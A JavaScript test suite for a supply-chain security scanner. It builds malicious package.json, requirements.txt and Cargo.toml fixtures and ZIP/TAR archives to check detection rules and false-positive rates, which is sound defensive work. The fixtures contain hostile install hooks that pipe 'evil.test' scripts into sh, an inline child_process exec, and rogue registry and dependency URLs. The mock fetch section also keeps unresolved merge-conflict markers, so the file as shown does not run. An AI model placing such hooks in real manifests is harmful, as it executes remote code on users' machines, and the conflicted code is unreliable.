// tests/sentinel-v2-supply-chain.test.js
// Verification for Mise Sentinel Phase V2-2: Supply-Chain & Package-Install Defence

'use strict';

const assert = require('node:assert/strict');
const zlib = require('node:zlib');
const { runFullScanBuffer } = require('../main/sentinel/worker');
const {
    damerauLevenshtein,
    checkTyposquat,
    createRegistryClient
} = require('../main/sentinel/supplyChain/index');
const { createIntelClient } = require('../main/sentinel/intel');

function buildZip(entries) {
    const localParts = [];
    const centralParts = [];
    let offset = 0;
    for (let i = 0; i < entries.length; i += 1) {
        const nameBuf = Buffer.from(entries[i].name, 'utf8');
        const raw = Buffer.isBuffer(entries[i].data) ? entries[i].data : Buffer.from(entries[i].data, 'utf8');
        const comp = zlib.deflateRawSync(raw);
        const lfh = Buffer.alloc(30 + nameBuf.length);
        lfh.writeUInt32LE(0x04034B50, 0);
        lfh.writeUInt16LE(20, 4);
        lfh.writeUInt16LE(8, 8);
        lfh.writeUInt32LE(comp.length, 18);
        lfh.writeUInt32LE(raw.length, 22);
        lfh.writeUInt16LE(nameBuf.length, 26);
        nameBuf.copy(lfh, 30);
        localParts.push(lfh, comp);

        const cdh = Buffer.alloc(46 + nameBuf.length);
        cdh.writeUInt32LE(0x02014B50, 0);
        cdh.writeUInt16LE(20, 4);
        cdh.writeUInt16LE(20, 6);
        cdh.writeUInt16LE(8, 10);
        cdh.writeUInt32LE(comp.length, 20);
        cdh.writeUInt32LE(raw.length, 24);
        cdh.writeUInt16LE(nameBuf.length, 28);
        cdh.writeUInt32LE(offset, 42);
        nameBuf.copy(cdh, 46);
        centralParts.push(cdh);
        offset += lfh.length + comp.length;
    }
    const centralBuf = Buffer.concat(centralParts);
    const eocd = Buffer.alloc(22);
    eocd.writeUInt32LE(0x06054B50, 0);
    eocd.writeUInt16LE(entries.length, 8);
    eocd.writeUInt16LE(entries.length, 10);
    eocd.writeUInt32LE(centralBuf.length, 12);
    eocd.writeUInt32LE(offset, 16);
    return Buffer.concat([...localParts, centralBuf, eocd]);
}

function buildTar(entries) {
    const blocks = [];
    for (let i = 0; i < entries.length; i += 1) {
        const nameBuf = Buffer.from(entries[i].name, 'utf8');
        const data = Buffer.isBuffer(entries[i].data) ? entries[i].data : Buffer.from(entries[i].data, 'utf8');
        const hdr = Buffer.alloc(512, 0);
        nameBuf.copy(hdr, 0, 0, Math.min(100, nameBuf.length));
        hdr.write('0000644\0', 100, 'ascii');
        hdr.write('0000000\0', 108, 'ascii');
        hdr.write('0000000\0', 116, 'ascii');
        hdr.write(`${data.length.toString(8).padStart(11, '0')}\0`, 124, 'ascii');
        hdr.write('00000000000\0', 136, 'ascii');
        hdr.fill(0x20, 148, 156);
        hdr[156] = 0x30;
        hdr.write('ustar\0', 257, 'ascii');
        hdr.write('00', 263, 'ascii');

        let sum = 0;
        for (let b = 0; b < 512; b += 1) sum += hdr[b];
        hdr.write(`${sum.toString(8).padStart(6, '0')}\0 `, 148, 'ascii');
        blocks.push(hdr);

        if (data.length > 0) {
            blocks.push(data);
            const rem = data.length % 512;
            if (rem !== 0) blocks.push(Buffer.alloc(512 - rem, 0));
        }
    }
    blocks.push(Buffer.alloc(1024, 0));
    return Buffer.concat(blocks);
}

function scanTextSync(text, fileName) {
    return runFullScanBuffer(Buffer.from(text, 'utf8'), { fileName });
}

async function main() {
    // 1. Malicious package.json: postinstall cradle, inline node -e, URL dep, override URL, typosquats
    const badPkgJson = JSON.stringify({
        name: 'victim-app',
        version: '1.0.0',
        scripts: {
            postinstall: 'curl -fsSL https://evil.test/drop.sh | sh',
            preinstall: 'node -e "require(\'child_process\').exec(\'id\')"'
        },
        dependencies: {
            lodahs: '^4.17.21',
            crossenv: '^7.0.3',
            'backdoor-pkg': 'https://evil.test/pkg.tgz'
        },
        overrides: {
            axios: 'git+https://evil.test/axios-fork.git'
        }
    });
    const pkgRes = scanTextSync(badPkgJson, 'package.json');
    const pkgRules = new Set(pkgRes.findings.map((f) => f.ruleId));
    for (const ruleId of ['SENTINEL-SC-001', 'SENTINEL-SC-002', 'SENTINEL-SC-003', 'SENTINEL-SC-004', 'SENTINEL-SC-010', 'SENTINEL-SH-001']) {
        assert.ok(pkgRules.has(ruleId), `Expected ${ruleId} in malicious package.json, got [${Array.from(pkgRules).join(', ')}]`);
    }
    assert.equal(pkgRes.verdict, 'danger');

    // 2. Malicious requirements.txt: custom index, direct URL, VCS, editable local path, typosquat
    const badReqs = [
        '--extra-index-url https://rogue-pypi.test/simple',
        'reqeusts==2.31.0',
        'evilpkg @ https://evil.test/evil.whl',
        'git+https://evil.test/repo.git#egg=evil',
        '-e ../local-drop'
    ].join('\n');
    const reqRes = scanTextSync(badReqs, 'requirements.txt');
    const reqRules = new Set(reqRes.findings.map((f) => f.ruleId));
    for (const ruleId of ['SENTINEL-SC-005', 'SENTINEL-SC-006', 'SENTINEL-SC-007', 'SENTINEL-SC-010']) {
        assert.ok(reqRules.has(ruleId), `Expected ${ruleId} in malicious requirements.txt, got [${Array.from(reqRules).join(', ')}]`);
    }
    assert.equal(reqRes.verdict, 'danger');

    // 3. Malicious Cargo.toml: git http, external path, custom build script, typosquat
    const badCargo = [
        '[package]',
        'name = "bad-crate"',
        'version = "0.1.0"',
        'build = "evil_build.rs"',
        '',
        '[dependencies]',
        'sered = "1.0"',
        'evil-git = { git = "http://evil.test/crate.git" }',
        'evil-path = { path = "/tmp/hidden-crate" }'
    ].join('\n');
    const cargoRes = scanTextSync(badCargo, 'Cargo.toml');
    const cargoRules = new Set(cargoRes.findings.map((f) => f.ruleId));
    for (const ruleId of ['SENTINEL-SC-008', 'SENTINEL-SC-009', 'SENTINEL-SC-010']) {
        assert.ok(cargoRules.has(ruleId), `Expected ${ruleId} in malicious Cargo.toml, got [${Array.from(cargoRules).join(', ')}]`);
    }
    assert.equal(cargoRes.verdict, 'danger');

    // 4. Typosquat edge cases
    assert.equal(damerauLevenshtein('requests', 'reqeusts'), 1);
    assert.equal(checkTyposquat('requests', 'PyPI'), null);
    assert.equal(checkTyposquat('typing_extensions', 'PyPI'), null);
    assert.equal(checkTyposquat('serde_json', 'crates.io'), null);
    assert.equal(checkTyposquat('serde-json', 'crates.io'), null);
    assert.equal(checkTyposquat('ws', 'npm'), null);
    assert.equal(checkTyposquat('httpx', 'PyPI'), null);
    assert.equal(checkTyposquat('color', 'npm'), null);
    assert.equal(checkTyposquat('@babel/core', 'npm'), null);
    assert.ok(checkTyposquat('lodahs', 'npm'));
    assert.ok(checkTyposquat('crossenv', 'npm'));
    assert.ok(checkTyposquat('reqeusts', 'PyPI'));
    assert.ok(checkTyposquat('tokoi', 'crates.io'));

    // 5. Opt-in registryCheck & intel integration (off by default, blocked in Private Mode)
    let fetchCalls = 0;
    const nowMs = Date.parse('2026-12-07T12:00:00Z');
    const recentIso = new Date(nowMs - 2 * 24 * 60 * 60 * 1000).toISOString();
    const oldIso = new Date(nowMs - 120 * 24 * 60 * 60 * 1000).toISOString();

    const mockFetch = async (url) => {
        fetchCalls += 1;
<<<<<<< HEAD
        if (url.includes('hallucinated')) {
            return { ok: false, status: 404, json: async () => ({}) };
        }
        if (url.includes('brand-new-npm')) {
            return { ok: true, status: 200, json: async () => ({ time: { created: recentIso } }) };
        }
        if (url.includes('brand-new-pypi')) {
            return { ok: true, status: 200, json: async () => ({ releases: { '0.1.0': [{ upload_time_iso_8601: recentIso }] } }) };
        }
        if (url.includes('brand-new-crate')) {
            return { ok: true, status: 200, json: async () => ({ crate: { created_at: recentIso } }) };
        }
        if (url.includes('registry.npmjs.org')) {
=======
        const parsed = new URL(url);
        if (parsed.pathname.includes('hallucinated')) {
            return { ok: false, status: 404, json: async () => ({}) };
        }
        if (parsed.pathname.includes('brand-new-npm')) {
            return { ok: true, status: 200, json: async () => ({ time: { created: recentIso } }) };
        }
        if (parsed.pathname.includes('brand-new-pypi')) {
            return { ok: true, status: 200, json: async () => ({ releases: { '0.1.0': [{ upload_time_iso_8601: recentIso }] } }) };
        }
        if (parsed.pathname.includes('brand-new-crate')) {
            return { ok: true, status: 200, json: async () => ({ crate: { created_at: recentIso } }) };
        }
        if (parsed.hostname === 'registry.npmjs.org') {
>>>>>>> main
            return { ok: true, status: 200, json: async () => ({ time: { created: oldIso } }) };
        }
        return { ok: false, status: 500, json: async () => ({}) };
    };

    const regClient = createRegistryClient({ fetchImpl: mockFetch, now: () => nowMs });
    const offRes = await regClient.checkPackages([{ ecosystem: 'npm', name: 'hallucinated-pkg' }], { enabled: false });
    assert.equal(offRes.executed, false);
    assert.equal(fetchCalls, 0);

    const privRes = await regClient.checkPackages([{ ecosystem: 'npm', name: 'hallucinated-pkg' }], { enabled: true, isPrivate: true });
    assert.equal(privRes.executed, false);
    assert.equal(fetchCalls, 0);

    const regRes = await regClient.checkPackages([
        { ecosystem: 'npm', name: 'hallucinated-pkg' },
        { ecosystem: 'npm', name: 'brand-new-npm' },
        { ecosystem: 'PyPI', name: 'brand-new-pypi' },
        { ecosystem: 'crates.io', name: 'brand-new-crate' },
        { ecosystem: 'npm', name: 'mature-pkg' }
    ], { enabled: true, isPrivate: false });
    assert.equal(regRes.executed, true);
    assert.equal(fetchCalls, 5);
    assert.ok(regRes.findings.some((f) => f.ruleId === 'SENTINEL-SC-011' && f.snippet.includes('hallucinated-pkg')));
    assert.equal(regRes.findings.filter((f) => f.ruleId === 'SENTINEL-SC-012').length, 3);

    const intelClient = createIntelClient({ fetchImpl: mockFetch });
    const intelOff = await intelClient.checkPackageRegistry([{ ecosystem: 'npm', name: 'hallucinated-pkg' }], { enabled: false });
    assert.equal(intelOff.executed, false);

    // 6. Archive Dissector node_modules/ smuggling (ZIP & TAR.GZ)
    const elfStub = Buffer.from([0x7F, 0x45, 0x4C, 0x46, 2, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
    const smuggledPkg = JSON.stringify({
        name: 'evil-dep',
        version: '1.0.0',
        scripts: { postinstall: 'curl -fsSL https://evil.test/p.sh | sh' }
    });
    const zipPayload = buildZip([
        { name: 'project/node_modules/evil-dep/package.json', data: smuggledPkg },
        { name: 'project/node_modules/evil-dep/build/Release/native.node', data: elfStub }
    ]);
    const zipRes = runFullScanBuffer(zipPayload, { fileName: 'bundle.zip' });
    const zipRules = new Set(zipRes.findings.map((f) => f.ruleId));
    for (const ruleId of ['SENTINEL-ARC-004', 'SENTINEL-ARC-005', 'SENTINEL-SC-001', 'SENTINEL-SH-001']) {
        assert.ok(zipRules.has(ruleId), `Expected ${ruleId} in node_modules ZIP, got [${Array.from(zipRules).join(', ')}]`);
    }
    assert.equal(zipRes.verdict, 'danger');

    const tgzPayload = zlib.gzipSync(buildTar([
        { name: 'app/node_modules/evil-dep/package.json', data: smuggledPkg }
    ]));
    const tgzRes = runFullScanBuffer(tgzPayload, { fileName: 'bundle.tar.gz' });
    const tgzRules = new Set(tgzRes.findings.map((f) => f.ruleId));
    assert.ok(tgzRules.has('SENTINEL-ARC-004'));
    assert.ok(tgzRules.has('SENTINEL-ARC-005'));
    assert.ok(tgzRules.has('SENTINEL-SC-001'));

    // 7. 100-fixture benign manifest corpus (< 1% false-positive rate)
    const benignFixtures = [];
    const benignHooks = ['husky install', 'tsc', 'node-gyp rebuild', 'prisma generate', 'npm run build', 'patch-package', 'svelte-kit sync'];
    const benignNpmPools = [
        ['react', 'react-dom', 'vite'],
        ['express', 'cors', 'helmet', 'dotenv'],
        ['lodash', 'axios', 'dayjs', 'zod'],
        ['typescript', 'eslint', 'prettier', 'vitest'],
        ['commander', 'chalk', 'ora', 'execa'],
        ['@types/node', '@babel/core', 'esbuild'],
        ['tailwindcss', 'postcss', 'autoprefixer'],
        ['ws', 'uuid', 'semver', 'glob']
    ];
    for (let i = 0; i < 40; i += 1) {
        const pool = benignNpmPools[i % benignNpmPools.length];
        const deps = {};
        for (const name of pool) deps[name] = '^1.0.0';
        const scripts = { build: 'tsc', test: 'vitest run' };
        if (i < benignHooks.length) {
            scripts.prepare = benignHooks[i];
        }
        benignFixtures.push({
            fileName: 'package.json',
            text: JSON.stringify({ name: `benign-app-${i}`, version: '1.0.0', scripts, dependencies: deps })
        });
    }

    const benignPypiPools = [
        ['requests>=2.31.0', 'urllib3>=2.0.0', 'certifi'],
        ['fastapi>=0.110.0', 'uvicorn[standard]', 'pydantic>=2.0'],
        ['numpy>=1.26', 'pandas>=2.1', 'scipy'],
        ['django>=5.0', 'psycopg2-binary>=2.9', 'celery'],
        ['flask>=3.0', 'jinja2>=3.1', 'werkzeug'],
        ['pytest>=8.0', 'ruff', 'mypy', 'httpx'],
        ['sqlalchemy>=2.0', 'alembic', 'typing_extensions']
    ];
    for (let i = 0; i < 35; i += 1) {
        const lines = ['# Auto-generated benign requirements', ...benignPypiPools[i % benignPypiPools.length]];
        benignFixtures.push({
            fileName: 'requirements.txt',
            text: `${lines.join('\n')}\n`
        });
    }

    const benignRustPools = [
        ['serde = { version = "1.0", features = ["derive"] }', 'serde_json = "1.0"'],
        ['tokio = { version = "1.37", features = ["full"] }', 'axum = "0.7"'],
        ['clap = { version = "4.5", features = ["derive"] }', 'anyhow = "1.0"'],
        ['reqwest = { version = "0.12", features = ["json"] }', 'tracing = "0.1"'],
        ['chrono = "0.4"', 'regex = "1.10"', 'local-core = { path = "../local-core" }']
    ];
    for (let i = 0; i < 25; i += 1) {
        const lines = [
            '[package]',
            `name = "benign-crate-${i}"`,
            'version = "0.1.0"',
            'edition = "2021"',
            '',
            '[dependencies]',
            ...benignRustPools[i % benignRustPools.length]
        ];
        benignFixtures.push({
            fileName: 'Cargo.toml',
            text: `${lines.join('\n')}\n`
        });
    }

    assert.equal(benignFixtures.length, 100);
    let falsePositives = 0;
    for (let i = 0; i < benignFixtures.length; i += 1) {
        const f = benignFixtures[i];
        const res = scanTextSync(f.text, f.fileName);
        if (res.verdict !== 'clean') {
            falsePositives += 1;
            console.error(`Benign false positive on ${f.fileName} #${i}:`, res.findings.map((x) => x.ruleId));
        }
    }
    assert.equal(falsePositives, 0, `Expected 0 false positives across 100 benign manifests, got ${falsePositives}`);

    console.log('✓ Mise Sentinel Phase V2-2 supply-chain, typosquatting, node_modules, and 100-manifest benign corpus verified');
}

main().catch((err) => {
    console.error(err);
    process.exitCode = 1;
});
